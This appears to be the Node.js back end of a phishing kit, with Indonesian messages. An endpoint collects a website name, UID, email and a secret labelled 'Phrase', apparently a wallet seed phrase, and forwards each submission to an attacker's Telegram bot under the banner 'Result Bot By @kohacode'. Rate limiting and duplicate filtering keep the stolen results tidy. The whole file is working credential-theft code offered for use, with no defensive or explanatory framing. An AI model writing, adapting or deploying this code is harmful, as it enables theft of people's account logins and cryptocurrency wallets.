const express = require('express');
const cors = require('cors');
const axios = require('axios');
const crypto = require('crypto');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json());

const ipRequestCounts = new Map();
const MAX_REQUESTS_PER_IP = 2;

function ipLimiter(req, res, next) {
  const ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress;
  const count = ipRequestCounts.get(ip) || 0;

  if (count >= MAX_REQUESTS_PER_IP) {
    return res.status(429).json({ error: 'Batas 2 data per IP telah tercapai.' });
  }

  ipRequestCounts.set(ip, count + 1);
  next();
}

const recentHashes = new Map();
const EXPIRY_TIME_MS = 30 * 1000;

const telegramBot = require('./bots.js'); 

async function sendTelegramNotification(bot, message) {
  if (!bot.token || !bot.chatId) return;
  const url = `https://api.telegram.org/bot${bot.token}/sendMessage`;

  try {
    await axios.post(url, {
      chat_id: bot.chatId,
      text: message,
      parse_mode: 'Markdown'
    });
    console.log(`Notifikasi terkirim ke ${bot.name}`);
  } catch (err) {
    console.error(`❌ Gagal mengirim ke ${bot.name}:`, err.response?.data || err.message);
  }
}

app.post('/insertdata', ipLimiter, async (req, res) => {
  try {
    const { uid, websiteName, email, password } = req.body;
    if (!password) return res.status(400).json({ error: 'Password diperlukan.' });

    const hash = crypto.createHash('sha256').update(`${uid || 'none'}-${password}`).digest('hex');
    if (recentHashes.has(hash)) {
      return res.status(429).json({ error: 'Data duplikat terdeteksi.' });
    }

    recentHashes.set(hash, Date.now());
    setTimeout(() => recentHashes.delete(hash), EXPIRY_TIME_MS);

    const message = `
*Result Bot By @kohacode*

*Website:* \`${websiteName || 'N/A'}\`
*UID:* \`${uid || 'N/A'}\`
*Email:* \`${email || 'N/A'}\`
*Phrase:*
\`\`\`
${password}
\`\`\`
`;

    await sendTelegramNotification(telegramBot, message);
    
    res.status(200).json({ message: 'Notifikasi berhasil dikirim.' });

  } catch (err) {
    console.error('❌ Internal error:', err);
    res.status(500).json({ error: 'Internal Server Error', detail: err.message });
  }
});

app.get('/', (req, res) => {
  const filePath = path.join(__dirname, '../index.html');
  res.sendFile(filePath);
});

module.exports = app;

if (require.main === module) {
  const PORT = process.env.PORT || 3000;
  app.listen(PORT, () => {
    console.log(`Server aktif http://localhost:${PORT}`);
  });
}
